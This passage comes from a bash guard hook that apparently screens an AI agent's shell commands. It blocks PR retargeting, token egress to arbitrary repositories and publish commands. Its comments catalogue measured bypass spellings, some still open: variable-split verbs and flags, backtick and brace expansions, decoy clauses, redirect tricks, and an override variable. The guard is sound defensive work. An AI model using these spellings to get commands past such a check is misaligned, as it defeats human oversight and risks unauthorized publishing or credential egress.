    hits=$(printf '%s' "$1" | tr 'A-Z' 'a-z' | grep -obE "$(printf '%s' "$2" | tr 'A-Z' 'a-z')")
    [ -n "$hits" ] || return 0
    if out=$({ printf '%s\n\n' "$hits"; printf '%s' "$1"; } | awk '
        h == 0 {
          if ($0 == "") { h = 1; pos = 0; k = 1; next }
          i = index($0, ":")
          if (i < 2 || substr($0, 1, i - 1) !~ /^[0-9]+$/) { bad = 1; exit }
          n++; off[n] = substr($0, 1, i - 1) + 0; len[n] = length($0) - i
          next
        }
        {
          L = length($0)
          while (k <= n && off[k] < pos + L + 1) { print substr($0, off[k] - pos + 1, len[k]); k++ }
          pos += L + 1
        }
        END { exit (bad || h == 0 || k != n + 1) ? 1 : 0 }' 2>/dev/null) \
      && [ "$(printf '%s' "$out" | tr 'A-Z' 'a-z')" = "$(printf '%s\n' "$hits" | sed 's/^[0-9]*://')" ]; then
      printf '%s\n' "$out"; return 0
    fi
  fi
  printf '%s' "$1" | grep -oiE "$2"
}

[ -n "${ALLOW_OUTWARD_CLI:-}" ] && exit 0

# COMMAND-POSITION ANCHORS: defined AFTER lib/cmd-detect.sh is sourced (below),
# because _OUT_POS_PREFIX interpolates the lib's $_CMD_REDIR. Defining them here
# would reference an UNSET variable under this file's `set -u`, which is a hard
# error, not an empty expansion: the hook aborts with empty stdout and a dirtied
# stderr, and the suite goes 53/495. (Corrected 2026-09-07 — this used to read
# "the empty string — no error, suite green", inherited prose that had never been
# run. The bypass-open conclusion survives; the silent mechanism does not.)
# See the definitions further down.

# Leading boundary for the three DENY-ONLY flag checks (this file's --repo/-R,
# --auto-submit, and --admin scans). Two alternatives:
#   1. `^` or a character that is not part of a flag token — the original class.
#   2. A default-value parameter expansion's operator. Bash's `:-` and bare `-`
#      each consume exactly one literal `-` from the source text and leave the
#      REST of the word as the expansion, so `${x:---repo}` places a literal
#      `-` immediately before a real, functioning two-dash `--repo` — argv
#      genuinely carries the flag, but the original class (which rejects a
#      preceding dash) never matches it (finding C1,
#      outward-CLI-guard-folded-repair, 2026-09-05).
# Alternative 2 covers every bash `${PARAM:-...}`/`${PARAM-...}` PARAM shape
# that (a) is valid syntax immediately before `:-`/bare `-` and (b) can
# plausibly expand via that operator (i.e. PARAM can be unset or null),
# enumerated by grammar, not by the handful of examples an earlier revision
# happened to try — a per-example patch leaves whatever spelling wasn't
# tried:
#   - a NAME (`${x:-`), same as always.
#   - a positional parameter, one or more digits, single- or multi-digit
#     (`${1:-`, `${10:-`) — real bash, verified: unset positional params
#     default exactly like an unset NAME.
#   - indirect expansion, `!` followed by a NAME or a digit sequence
#     (`${!v:-`, `${!1:-`) — verified live: `${!1:-word}` really does fire
#     when $1 is unset, not just `${!v:-word}` for a NAME target.
#   - an array element or the array-KEYS-listing form, either bare or
#     bang-prefixed, with any bracket contents (`${a[0]:-`, `${a[@]:-`,
#     `${!a[@]:-`) — the bracket contents are never inspected; anything
#     without a literal `]` closes it.
#   - the "all positional parameters" specials, `@` and `*` (`${@:-`,
#     `${*:-`) — verified live: these DO default via `:-`/bare `-` when
#     there are zero positional parameters, exactly like a NAME.
#   - bare `!` alone (`${!:-`) — the last-background-PID special parameter,
#     commonly unset (nothing has ever been backgrounded) — DISTINCT from
#     indirect expansion, which needs a NAME/digit after the `!`.
# Deliberately excluded, each verified rather than assumed:
#   - `${?:-`, `${#:-`, `${$:-`, `${-:-` — $?, $#, $$, and $- are each
#     ALWAYS set to a non-empty string (verified: `0`, `0`, a PID, and a
#     flag string respectively, live), so `:-`/bare `-` never fires; none is
#     attacker-controlled either.
#   - `${#x:-` (the LENGTH operator) — not valid bash syntax at all when
#     combined with `:-`/bare `-` (verified: "bad substitution"), so it
#     cannot be swept in regardless of what this alternative matches.
#   - `${!prefix*}`/`${!prefix@}` (the variable-NAME-matching forms) — also
#     not valid bash syntax combined with `:-`/bare `-` (verified: "bad
#     substitution"); excluded structurally, not by omission.
#   - `:+` and `:=` are NOT covered by this alternative at all: `+`/`=`
#     already satisfy alternative 1, so a default-value OR assign-default
#     expansion using either operator already denies today, on every PARAM
#     shape, without needing a PARAM-aware alternative here.
# SAFE ONLY BECAUSE ALL THREE CONSUMERS ARE DENY-SHAPED — an added alternative
# here can only ever ADD a deny, never grant a carve-out. Verified by reading
# the call sites, not assumed: `scan_renderings`'s own precondition comment restricts
# it to deny-shaped callers, and `gh_pr_clause_has_repo`'s own comment states
# "`--repo`/`-R` only ever ADDS a deny, it never grants a carve-out" — its two
# callers both call `deny()` on a true result and do nothing on false.
# Anchoring the flag match immediately after the consumed operator also keeps
# this precise, not just wider, for every PARAM shape uniformly (not per-form
# special-casing): none of them can consume more than the operator's single
# mandatory `-`, so `${x:----admin}`, `${1:----admin}`, `${!v:----admin}`,
# `${a[0]:----admin}`, `${@:----admin}`, and `${!:----admin}` all leave a
# leftover bare dash before the flag text, which the class still rejects —
# verified live for each, not just the plain-NAME case.
_OUT_FLAG_LEAD='(^|[^-A-Za-z0-9]|\$\{(!([A-Za-z_][A-Za-z0-9_]*|[0-9]+)(\[[^]]*\])?|!|[A-Za-z_][A-Za-z0-9_]*(\[[^]]*\])?|[0-9]+|[@*]):?-)'

# `--repo`/`-R` in any spelling gh's flag parser accepts (`--repo v`,
# `--repo=v`, `"--repo" v`, `-R v`, `-Rv`). Case-SENSITIVE on purpose — see
# the header. Boundary class is "not a word/dash character" (plus the
# default-value-expansion alternative in `_OUT_FLAG_LEAD`) rather than
# strictly whitespace, exactly like the `--admin` check below, so a QUOTED
# flag name is still seen; `--repo`'s trailing boundary keeps a hypothetical
# `--repository` from matching, while `-R` deliberately has none so the glued
# `-Rowner/repo` form is caught.
_OUT_REPO_FLAG_RE="${_OUT_FLAG_LEAD}"'(--repo([^-A-Za-z0-9]|$)|-R)'

# gh_pr_clause_has_repo <subcommand-alternation> → exit 0 if the first
# `gh pr <sub>` clause in ANY of the seven renderings (deep, vanished, blind, the two comment-blind and the two heredoc ones) carries
# --repo/-R. (Said "$WORDS_DEEP" only until 2026-09-06; the fix for finding C3
# rewrote every comment INSIDE the function and left this summary one paragraph
# above it untouched — the exact comment-drift class this file's whole defect
# history is made of, caught in the same review round. See the function body.)
#
# CLAUSE-SCOPED, unlike the `--admin` check below: `--admin` survives a whole-command
# scan because it is a rare token, but `-R` is `cp -R`, `grep -R`, `ls -R`,
# `rsync -R`. A whole-$CMD scan denied `cp -R src dst && gh pr create --title
# x --body y` — i.e. this repo's own PR-creation pipeline (caught in review
# before it shipped). lib/cmd-detect.sh:242, the precedent this check follows,
# is likewise clause-scoped: it applies the identical regex to `$full_match`,
# never to the whole command.
# The caller has already established from $WORDS that a COMMAND-POSITION
# `gh pr <sub>` exists AND that there is EXACTLY ONE such occurrence — every
# call site denies outright on >1 occurrence before ever reaching this
# function (see GH_PR_MERGE_OCCURRENCES above and GH_PR_CREATE_OCCURRENCES
# below), so `head -1` here only ever sees the single real clause, never
# chooses among several. This was NOT always true for create/comment: an
# earlier revision counted occurrences for merge/api only, leaving `head -1`
# free to silently inspect a benign FIRST create/comment clause while a
# malicious `--repo` clause sat unexamined in a second one — unbounded PAT
# egress (review round 4, 2026-08-17).
# Cuts from $WORDS_DEEP (not raw $CMD) so the clause is found for the SAME
# spellings the caller's occurrence count matches, INCLUDING one hidden inside
# a live command substitution. Left on raw $CMD it silently returned an empty
# clause — and therefore ALLOWED — for `gh pr "create" --repo other/org`,
# unbounded PAT egress to an arbitrary repo (review, 2026-08-16). $WORDS_DEEP
# loses nothing this check needs: quote characters are already deleted, so a
# quoted `"--repo"` or `-R "other/org"` is still visible, while a MENTION
# inside a span collapses to one token (`--title usex--repoxcarefully`) whose
# `--repo` no longer sits at a token boundary and so cannot false-match. Deep,
# not shallow, is SAFE here (unlike the `gh pr merge --auto` CLAUSE below):
# `--repo`/`-R` only ever ADDS a deny, it never grants a carve-out.
gh_pr_clause_has_repo() {
  # CLAUSE BODY ADMITS AN fd-DUPLICATING `&` (2026-09-07). Same defect, same fix
  # and same justification as _GH_API_CUT below: `[^;&|]` excluded `&` to stop the
  # clause running past a command separator, but `2>&1`'s `&` is part of a
  # REDIRECT, so the clause truncated mid-token and the --repo flag was never
  # reached. Found by extending the gh api fix's own row set to this function
  # rather than assuming the two cuts differed. PRE-EXISTING on main:
  #
  #   gh pr comment 5 --body hi 2>&1 --repo other/org   -> ALLOWED on main
  #   gh pr create --title t 2>&1 --repo o/r            -> ALLOWED on main
  #
  # Both build a real cross-repo argv (argv-stub confirmed) -- PAT egress to an
  # arbitrary repository, the same class as this function's original CRITICAL.
  # `gh pr merge` masked the defect: it denies anyway when no --auto is present,
  # so only comment/create expose it.
  #
  # WHICH `&`s ARE ADMITTED, and the honest version of why. The admitted set is
  # the `&`-bearing REDIRECT operators: `&[0-9-]`, `&[<>]` and `[<>]&`. A bare
  # `&` stays excluded, so `&&` and a backgrounding `& ` still end the clause.
  #
  # An earlier revision justified this as "bash takes an fd only when a digit or
  # `-` follows, so a flag belonging to the NEXT command cannot be pulled in".
  # BOTH HALVES WERE WRONG, and security review constructed each:
  #   * the redirect-both operator is a redirect whose `&` is followed by
  #     neither a digit nor `-` -- which is how that spelling stayed ALLOWED
  #     after the first fix while its fd-duplicating twin denied.
  #   * a backgrounding `&` DOES pull the next command in when that command's
  #     NAME starts with a digit: bash backgrounds, the digit is the next
  #     command name, and its arguments follow. It over-DENIES.
  # So the true invariant is narrower: a following command can be absorbed only
  # when its name begins with a digit, `-`, `<` or `>`. That is an over-denial,
  # never a bypass, and this check is deny-shaped -- but the reason is recorded
  # accurately now, because on this file the next editor builds on the stated
  # invariant, not on the measurement.
  #
  # Monotone -- both call sites deny on true, so a longer clause can only ADD a
  # deny.
  #
  # (`local clause` was dropped here at the same time: the multi-clause rewrite
  # moved to `clauses`, declared at its own use site, and left the singular name
  # declared but unread -- a name a future assignment could silently reuse.)
  local rendering re="gh${_OUT_GH_GLOBALS}${_OUT_SEP}pr${_OUT_SEP}($1)([^;&|]|&[0-9-]|&[<>]|[<>]&|&?[<>]+&?[|!])*"
  # ADDED 2026-09-05 (vanishing sigil): both occurrence counters that gate this
  # function now read a per-rendering MAXIMUM, so the count can be 1 because
  # the VANISHED rendering saw a NAMESPACE-glued sigil (`gh pr${UNSET} comment`)
  # that WORDS_DEEP cannot see. In exactly that case this cut returns empty and
  # the --repo egress goes unexamined — the merge family closed while the
  # create/comment family stayed open, which is the selectively-applied-guard
  # defect in
  # docs/solutions/logic-errors/occurrence-ambiguity-guard-applied-selectively-not-uniformly-2026-08-17.md.
  # Detector and consumer move together. Each call site deny()s on a true result
  # with no carve-out branch, so an extra clause can only ever ADD a deny —
  # re-verified at BOTH call sites, not taken from this function's own comment.
  #
  # FIXED 2026-09-06 (security review of PR #926, finding C3). This was written
  # as "deep, ELSE vanished", gated `if [ -z "$clause" ]`. That gate made the
  # vanished rendering reachable ONLY when the deep cut came back empty — i.e.
  # only when the VERB was split. With a literal verb and a split FLAG the deep
  # cut is non-empty, so the fallback never ran, even though $WORDS_VANISHED for
  # that input is exactly `gh pr comment 5 --body hi --repo other/org`. MEASURED
  # ALLOW before this fix: `gh pr comment 5 --body hi --re${UNSET}po other/org`,
  # and the same shape on `gh pr create` — unbounded PAT egress to an arbitrary
  # repository, the precise bug this function exists to stop. The guard computed
  # the answer and then discarded it.
  #
  # THE RULE, and the one idea behind three of that review's four findings: a
  # SUBTRACTIVE rendering must be UNIONED IN, never SUBSTITUTED FOR, the deep
  # one. `if [ -z "$deep" ]; then use_vanished; fi` is substitution wearing a
  # fallback's clothes. cmd_words_deep APPENDS, so "a wider rendering can only
  # ADD a deny" is sound for it; cmd_words_vanished DELETES, and deletion
  # DISARMS any check whose trigger is a token's PRESENCE (`--repo` here, and
  # `--admin` / a literal HTTP method at the other two sites). Evaluate the
  # WHOLE predicate against EACH rendering and OR the results — never pick one.
  #
  # THE UNION EXTENDS TO CLAUSES, NOT JUST RENDERINGS — fixed 2026-09-07
  # (security review of the interior-redirect change). The previous line was
  # `grep -oiE "$re" | head -1`, defended by this claim:
  #
  #     "Per-rendering `head -1` stays correct: both call sites gate on an
  #      occurrence count that is already a per-rendering MAXIMUM, so reaching
  #      here means each rendering holds at most one clause."
  #
  # THAT CLAIM WAS FALSE, and the reason is a one-word difference nobody read:
  # the occurrence counters run the ANCHORED `GH_PR_MERGE_RE`/`GH_PR_CREATE_RE`
  # (both carry `${_OUT_POS_PREFIX}`), while `$re` here is the file's ONLY cut
  # with NO anchor at all. "Exactly one COMMAND-POSITION occurrence" and
  # "exactly one extractable clause" were therefore never the same quantity, and
  # a mention that is not in command position adds a clause the counter cannot
  # see. `head -1` then examines the DECOY and the real clause goes unexamined.
  #
  # MEASURED, this branch, before the fix — real argv taken from PATH-shadowed
  # argv-printing stubs, so these genuinely execute:
  #     echo gh >x pr merge && gh pr merge 42 --auto --repo o/r      -> ALLOW
  #     echo gh >x pr comment && gh pr comment 5 --body hi --repo o/r -> ALLOW
  #     echo gh >x pr create && gh pr create --title t --repo o/r     -> ALLOW
  # Each is unbounded PAT egress to an ARBITRARY repository — precisely what
  # this function exists to stop. The decoy needs no redirect to work at all
  # (`echo gh pr create && gh pr create --title t --repo o/r` allows on `main`
  # too, so the root cause PREDATES the absorber); widening `_OUT_SEP` merely
  # enlarged the set of decoy spellings from plain-spaced to every redirect
  # form, which is what turned specific `main` DENYs into ALLOWs.
  #
  # WHY THIS FILE'S OWN DEFENCES MISSED IT. The loop below already unions over
  # RENDERINGS, and that rule ("UNION, never SUBSTITUTE") was satisfied — every
  # rendering independently picked the same wrong clause, so no amount of
  # rendering-level unioning could help. The leftmost-selection defect lives
  # INSIDE a rendering. A union has to cover every axis on which the check can
  # pick one candidate out of several, and "which clause" was an axis nobody had
  # named.
  #
  # Scanning EVERY clause is monotone in the safe direction: this function's
  # result is consumed by two call sites that deny() on true with no carve-out
  # branch, so examining more text can only ever ADD a deny. That is the same
  # argument the vanished-rendering union rests on, applied one axis over.
  #
  # CAPTURE FIRST, THEN TEST — not `grep -oiE … | grep -Eq …`. This file runs
  # under `set -uo pipefail`, and an early-exiting reader makes the pipeline
  # report failure when `grep -q` stops at its first match and the writer takes
  # SIGPIPE (docs/rules/harness.md). Written as a pipeline this check would fail
  # OPEN on exactly the inputs it is supposed to catch.
  local clauses
  for rendering in "$WORDS_DEEP" "$WORDS_VANISHED" "$WORDS_VANISHED_BLIND" "$WORDS_UNCOMMENTED" "$WORDS_UNCOMMENTED_VANISHED" "$WORDS_HDC" "$WORDS_HDC_VANISHED" "$WORDS_UNESC"; do
    clauses=$(_out_grep_oi_own "$rendering" "$re")
    [ -n "$clauses" ] || continue
    # grep is line-oriented and `grep -o` puts each clause on its own line, so a
    # `--repo` cannot be forged across the seam between two clauses.
    grep -Eq "$_OUT_REPO_FLAG_RE" <<< "$clauses" && return 0
  done
  return 1
}

# _out_names_gh_repo → exit 0 when gh would take its repository from GH_REPO (rows GR,
# 2026-12-06). gh reads the variable on every command, so `GH_REPO=o/r gh pr comment 7` writes to
# o/r exactly as `--repo o/r` does — the retarget gh_pr_clause_has_repo refuses — and nothing in
# this file read it. True when $WORDS or any rendering in $WORDS_SCAN SETS the variable
# (`GH_REPO=…` alone or after `export`/`env`/`declare`; `export`, `declare`, `typeset`, `local`,
# `readonly` or `read` followed by the name; `printf -v GH_REPO`; a brace list in an argument of
# one of those, `env` or `printf`, which can build the name without spelling it:
# `export GH_REP{O=a/b,X=1}`, security review of rows GR), or for a GH_REPO already in this
# hook's environment, which a Bash command inherits too. A brace word before gh cannot be an
# assignment (bash finds assignments before it expands braces), so it is not read. A MENTION does not count: a heredoc PR
# body, a comment, a file name or `--body $GH_REPO` (code review of rows GR — the first version
# matched any whole word and denied this repo's own heredoc PR-body form). A quoted mention is one
# token in those renderings anyway. Over-reads, the safe direction: `echo GH_REPO=x` and a heredoc
# body line holding `GH_REPO=` deny. Case-sensitive: variable names are. Deny-shaped, like the
# function above: both call sites deny on true with no carve-out branch. TWIN: merge-review-guard.sh
# holds the same pattern after its cmd_gh_pr_ref call; change both.
_out_names_gh_repo() {
  [ -n "${GH_REPO:-}" ] && return 0
  grep -Eq '(^|[^A-Za-z0-9_])GH_REPO=|(^|[^A-Za-z0-9_])(export|declare|typeset|local|readonly|read)[[:space:]]([^;&|]*[[:space:]])?GH_REPO([^A-Za-z0-9_]|$)|-v[[:space:]]+GH_REPO([^A-Za-z0-9_]|$)|(^|[^A-Za-z0-9_])(export|declare|typeset|local|readonly|read|env|printf)[[:space:]]([^;&|]*[[:space:]])?[^[:space:];&|]*\{[^{}[:space:]]*(,|\.\.)[^{}[:space:]]*\}' <<< "$WORDS
$WORDS_SCAN"
}

# Crude, non-quote-aware smell test shared by ALL THREE fail-closed fallback
# paths below (no-jq; jq-envelope-unparseable; jq-present-but-lib-unsourceable
# or cmd_bare-broken). Kept in sync with the precise per-predicate patterns
# further down MANUALLY — every verb added to one list must be added to the
# other, or the fallback path is weaker than the precise path. $1 is raw,
# unblanked text (either the whole JSON envelope or an already-extracted
# command string — both are fine, this only greps for substrings).
#
# NEWLINE NORMALIZATION (review round 3): a shell line-continuation split the
# verb from its subcommand and defeated BOTH degraded paths for EVERY verb
# family. Two distinct mechanisms: the no-jq path scans the RAW, still-encoded
# JSON where a newline is the two-character escape `\n` — the literal byte `n`
# is a letter, so it breaks the `[^a-zA-Z]+` separator class; the other paths
# scan a DECODED string containing a real 0x0A, and grep is line-oriented, so
# the two tokens never share a line. Normalize both representations to a space
# BEFORE matching. Pure parameter expansion, NOT `tr`/`sed`: the no-jq path
# runs in an environment where those may be absent (its own test fixture links
# only bash/cat/grep), and depending on a tool that can be missing is precisely
# the bug C4 below fixes. Order matters — `\\n` (the raw envelope's escaped
# backslash + escaped newline) has `\n` as its tail, so the single `\n`
# substitution handles both spellings.
# Span-deleting rendering for the DEGRADED paths — the fail-closed mirror of
# lib/cmd-detect.sh:cmd_words_vanished, which those paths cannot reach (two of
# the three run precisely BECAUSE the lib or awk is unavailable). Sets the
# global $_OUT_CRUDE_VANISHED; bash 3.2 has no nameref and a command
# substitution would fork, so a global is the calling convention.
#
# ONE CALLER, AND THAT IS LOAD-BEARING: crude_smells_outward, which UNIONS this
# rendering with the untouched original. Every safety claim below depends on
# that union, so it is stated as a property of the caller and not of this
# function. (2026-09-06: a second caller was added in the fast path, inherited
# this function's safety sentences, and the sentences were false for it. The
# second caller has been removed. If you add one, re-derive every claim here
# against ITS contract — that inheritance is the exact defect that produced
# three rounds of CRITICALs on this file.)
#
# PURE PARAMETER EXPANSION, deliberately: no awk, no sed, no tr. The no-jq
# path's own test fixture links only bash/cat/grep, and depending on a tool
# that can be absent is precisely the failure class these fallbacks exist for
# (the same reason the newline normalization above is `${t//...}` and not `tr`).
#
# CRUDE, AND KNOWN-INCOMPLETE. It ends a span at the FIRST closer character. That
# is wrong whenever a closer sits INSIDE the span, and the output is then not a
# wider deletion but a WRONG one — a strict prefix removed, its tail left wedged
# between the two halves that were supposed to rejoin:
#
#   in    : e$(: $(:))as update --branch preview
#   crude : e)as update --branch preview      <- stray `)`, no `eas` needle
#   awk   : eas update --branch preview       <- cmd_words_vanished, correct
#
# THREE REVIEW ROUNDS ESTABLISHED THAT THIS CANNOT BE PATCHED HERE, and the
# history is recorded because the next reader's first instinct will be to try
# again. Three successive attempts to decide reliability from the text —
# "superset deletion", then "any quote is ambiguous", then "an ODD quote count
# is ambiguous" — each looked sound, each shipped, and each was defeated by a
# construction the enumeration had not anticipated: a nested `$( )`, then a
# quote of one type nested inside the other (`e$(: '"' "a)b" )as update`, whose
# quote counts are both EVEN while the closer is genuinely inside quotes), then
# constructs carrying NO sigil digraph at all — a bare `(` subshell
# (`e$( (echo) )as update`) and a `case` arm's `)`
# (`e$(case x in a) : ;; esac)as update`). Every one of those was a live ALLOW
# of a real OTA publish. The pattern is not bad luck: deciding where a span ends
# requires the depth- and quote-stateful scanner in lib/cmd-detect.sh, and this
# function runs where that lib is by definition unavailable.
#
# So this function makes NO reliability claim, and no caller may infer one. Its
# output is a HINT that is unioned in, never a rendering anything is decided
# from. The fast path does not consult it at all — see the STAGE 3 block, which
# declines outright rather than trusting any answer from here.
#
# WHAT THIS COSTS, stated rather than hidden. TWO DISTINCT residuals, not one —
# they were collapsed into a single sentence until round 4 and they have
# different mechanisms and different blast radii:
#
#   (a) SPAN-END MISJUDGED. A nested or quoted-closer span ends at the wrong
#       `)`, so the deletion is wrong rather than merely absent:
#       `e$(: $(:))as update --branch preview` is ALLOWED on the three degraded
#       paths. Scope: the one malformed span.
#
#   (b) SCAN ABANDONED. An opener with NO closer anywhere after it hits the
#       `*) s="$rest"; break` arm, which appends the entire remainder verbatim
#       and stops looking. Every later span — however well-formed — goes
#       undeleted. This scan is character-based and has no quote awareness, so
#       an INERT opener inside quotes is enough to trigger it:
#
#         in : `: '$(' ; e${UNSET}as update --branch preview`
#         out: `: '' ; e${UNSET}as update --branch preview`   <- ${UNSET} intact
#
#       so `eas` never forms and the command ALLOWS on all three degraded paths,
#       while the same command without the leading `: '$('` DENIES on all four.
#       Scope: the whole rest of the command, which is why it is worth naming
#       separately — (a) loses one span, (b) loses every span after the first
#       unterminated opener. Also reachable without any quoting via the JSON
#       envelope, if a field ordered before `command` happens to contain a lone
#       `$(`.
#
# Those paths run only when jq, awk, or the lib is already broken. Deliberately
# NOT fixed here: making the loop skip an unterminated opener and keep scanning
# is a fourth attempt to decide span boundaries from text alone, and the first
# three each shipped and were each defeated. Documented in DOCUMENTED RESIDUALS
# rather than papered over — claiming closure this function does not have is
# what made three review rounds block.
#
# THE CAP IS DERIVED FROM THE INPUT, not a magic number. It was a fixed 200, and
# that was itself a live bypass with a sharp edge: 199 leading `${z}` spans
# before `g${x}h pr merge 42` DENIED (200 spans, all processed) and 200 ALLOWED
# (201 spans, the last one unreached). Every successful iteration consumes at
# least TWO characters — an opener and its closer — so `length + 8` cannot be
# reached by any input and the cap is a non-termination backstop rather than a
# limit on what is scanned. (Stated as "the two-character opener" until
# 2026-09-06: wrong for the backtick arm, whose opener is one character. The
# bound is unaffected — it rests on opener+closer, not on the opener alone.)
_out_crude_vanish() {
  local s="$1" out="" x rest close best kind n=0 pb pp pt
  local cap=$(( ${#1} + 8 ))
  while [ "$n" -lt "$cap" ]; do
    n=$((n + 1))
    pb=-1; pp=-1; pt=-1
    # `${s%%pat*}` keeps the text before the FIRST occurrence, so its length is
    # that occurrence's offset. Three separate `case` tests, not one regex:
    # this must run where `grep` is the only external binary available.
    case "$s" in *'${'*) x=${s%%'${'*}; pb=${#x} ;; esac
    case "$s" in *'$('*) x=${s%%'$('*}; pp=${#x} ;; esac
    case "$s" in *'`'*)  x=${s%%'`'*};  pt=${#x} ;; esac
    best=-1; kind=
    [ "$pb" -ge 0 ] && { best=$pb; kind=b; }
    [ "$pp" -ge 0 ] && { [ "$best" -lt 0 ] || [ "$pp" -lt "$best" ]; } && { best=$pp; kind=p; }
    [ "$pt" -ge 0 ] && { [ "$best" -lt 0 ] || [ "$pt" -lt "$best" ]; } && { best=$pt; kind=t; }
    [ "$best" -ge 0 ] || break
    case "$kind" in
      b) rest=${s#*'${'}; close='}' ;;
      p) rest=${s#*'$('}; close=')' ;;
      t) rest=${s#*'`'};  close='`' ;;
    esac
    out="$out${s:0:$best}"
    case "$rest" in
      *"$close"*) s=${rest#*"$close"} ;;
      # Unterminated opener: nothing to delete, so keep the remainder and stop.
      *) s="$rest"; break ;;
    esac
  done
  _OUT_CRUDE_VANISHED="$out$s"
}

crude_smells_outward() {
  local t=${1//$'\n'/ }
  t=${t//\\n/ }
  # Strip quote/backslash/$ characters (review round 4, 2026-08-17): this is a
  # non-quote-aware smell test by design, but leaving these characters in
  # place let a $-sigil-split verb (`e$'a's update`, which cmd_words itself
  # reconstructs to `eas update`) hide from every regex below, all of which
  # require the verb's letters adjacent. Stripping only ever REMOVES
  # punctuation, never letters, so it can only make this fail-closed check
  # fire MORE often, never less — the safe direction for a fallback that only
  # runs when everything else (jq, awk, or the lib itself) is already broken.
  # Degraded-path mirror of the precise narrow-deny rule, and it MUST run here
  # — before the `$` strip on the next line, which is the only reason the sigil
  # is still visible at all. Without this the narrow deny would exist only on
  # the precise path, leaving the degraded path exactly as open as the ruling's
  # rejected option (b); the verified cause of that fail-open is the LETTERS
  # INSIDE an expansion (`${v:-merge}`) breaking the `[^a-zA-Z]+` separator
  # class every pattern below relies on.
  #
  # This function is deliberately neither quote- nor grammar-aware, so it
  # cannot tell WHICH expansion supplies WHAT — but a gated binary name sharing
  # a command segment with an expansion sigil is unverifiable HERE by
  # construction, and this path's whole contract is to fail CLOSED (it only
  # runs when jq, awk, or the lib is already broken). That posture is already
  # established: it denies every `gh api` and every `gh pr merge` regardless of
  # flags, and denies quoted mentions the precise path allows.
  #
  # The `[^;&|]*` segment class keeps it inside ONE command, so an unrelated
  # `$VAR` after a `&&` cannot reach back to an earlier gated binary.
  #
  # BOTH sigils, not just `$`. A backtick substitution carries no `$` at all,
  # so a `$`-only class left `gh pr me``rge 42` ALLOWED on all three degraded
  # paths while the precise path denied it — measured, not predicted, via
  # repro-outward-cli-corpus.sh's `mid-backtick` row, which was the single
  # remaining degraded ALLOW after the `$` mirror landed. Adding one character
  # to the class closes it, in the same fail-closed direction as everything
  # else in this function.
  #
  # PLUS a brace RANGE ({X..Y}) alternative (2026-09-14,
  # todos/archive/P2-2026-09-06-outward-cli-guard-brace-range-splits-token-with-no-sigil.md).
  # A brace range reconstructs a split VERB the identical way `$`/backtick do
  # (`eas up{d..d}ate` — `eas` intact, `{d..d}` follows in the same segment)
  # but carries neither sigil, so it was invisible to this line even after the
  # 2026-08-17 backtick fix. Same VERB-position-only coverage as the precise
  # path's sibling fix: the binary NAME must still be intact for the
  # alternation above to anchor on it at all, so a split BINARY NAME
  # (`{e..e}as update`) stays a documented residual here too — closing it
  # would need `_out_crude_vanish` to also delete brace-range spans, which is
  # the deleting-rendering this todo's Scope Contract forbids adding. NEVER
  # EVALUATES the range (single- or multi-value denied identically), same
  # ruling as the precise path.
  #
  # PLUS a brace LIST ({a,b}) alternative (2026-09-16,
  # todos/archive/P2-2026-09-14-brace-list-expansion-reconstructs-a-gated-verb.md).
  # Same VERB-position-only coverage as the precise path's sibling fix, for
  # the identical reason as the brace-RANGE alternative immediately above: a
  # split BINARY NAME (`{e,e}as update`) stays a documented residual here too.
  # NEVER EVALUATES the list (which alternative bash would pick), same ruling
  # as the precise path.
  grep -Eq '(^|[^a-zA-Z])(eas|railway|npm|pnpm|yarn|gh)[^;&|]*([$`]|\{[A-Za-z0-9]+\.\.[A-Za-z0-9]+(\.\.[+-]?[A-Za-z0-9]+)?\}|\{[^{}]*,[^{}]*\})' <<< "$t" && return 0
  # ADDED 2026-09-06 (security review of PR #926, finding C1 — the DEGRADED
  # half). The mirror just above requires the gated binary NAME to survive
  # intact, with a sigil somewhere after it. That covers a split VERB
  # (`eas up${UNSET}date` — `eas` is intact, `$` follows) but is structurally
  # unable to cover a split BINARY NAME: `e${UNSET}as update` contains no
  # literal `eas` at all, so no pattern anchored on the name can fire, and the
  # character strip on the next line cannot help either — it removes the `$`
  # and yields `e{UNSET}as`, never `eas`. Rejoining a name split by a span
  # requires deleting the SPAN, which is a strictly larger operation than
  # deleting characters. Measured before this fix: `e${UNSET}as update
  # --branch preview` (an OTA publish to end users), `n${UNSET}pm publish`,
  # `g${UNSET}h pr merge 42`, `g${UNSET}h api repos/o/r -X POST` and
  # `rail${UNSET}way up` all ALLOWED on all three degraded paths, while the
  # precise path denied them — the exact "fixed on one path only" shape the
  # mirror above was itself added to prevent.
  #
  # UNIONED IN, NOT SUBSTITUTED FOR the original — the rule the whole review
  # turns on. The renderings are newline-joined and grep is line-oriented, so
  # each is matched independently and the seam cannot spell a verb present in
  # neither (the same construction, and the same reason, as scan_renderings
  # below). Substituting would trade this family for the ones the untouched
  # rendering catches.
  # UNIONED IN, never SUBSTITUTED FOR the original. The renderings are
  # newline-joined and grep is line-oriented, so each is matched independently
  # and the seam cannot spell a verb present in neither — the same construction
  # and the same reason as scan_renderings below.
  #
  # SIMPLIFIED 2026-09-06 (round-3 review). Two additions from the previous round
  # were REMOVED rather than repaired, because both were unsound in the same way:
  #   - A GREEDY second rendering (first opener to LAST closer, in one bite). It
  #     was justified as "over-deletion, which is the safe direction, and harmless
  #     because it is unioned". False: for a nested span greedy was the ONLY
  #     rendering that reconstructed the needle, so its over-deletion WAS the
  #     miss — any `)` occurring after the verb swallowed it, and
  #     `e$(: $(:))as update --branch preview && (echo done)` ALLOWED on all
  #     three degraded paths while the version without the trailing subshell
  #     denied. A union cannot restore what no rendering holds.
  #   - A crude JSON-envelope trim, to stop the envelope's own trailing `"}}`
  #     from being the last closer greedy found. It was measured against this
  #     project's real transcripts afterwards: 247/247 real Bash envelopes carry
  #     a `description` (and often a `timeout`) AFTER `command`, so the `"}}`
  #     anchor only ever fired for the TEST HARNESS's envelope shape. It was
  #     tuned to the fixture, not to production. (That 247/247 came from local
  #     transcript .jsonl files, which this repo does not track — dated evidence
  #     for a mechanism now DELETED, not a claim anyone need re-verify. The
  #     conclusion it supported stands on its own: the anchor assumed `command`
  #     was the envelope's last key, and the harness was the only place that
  #     was true.)
  # Neither is replaced with a third hand-rolled scanner. The residuals — a
  # misjudged span end (a), and a scan abandoned at an unterminated opener (b),
  # both on the degraded paths — are recorded in DOCUMENTED RESIDUALS and above
  # _out_crude_vanish instead. A stated residual is honest; a
  # scanner that looks sound until someone constructs the case it missed is what
  # three review rounds have now shown this position cannot support.
  if case "$t" in *'${'*|*'$('*|*'`'*) true ;; *) false ;; esac; then
    _out_crude_vanish "$t"
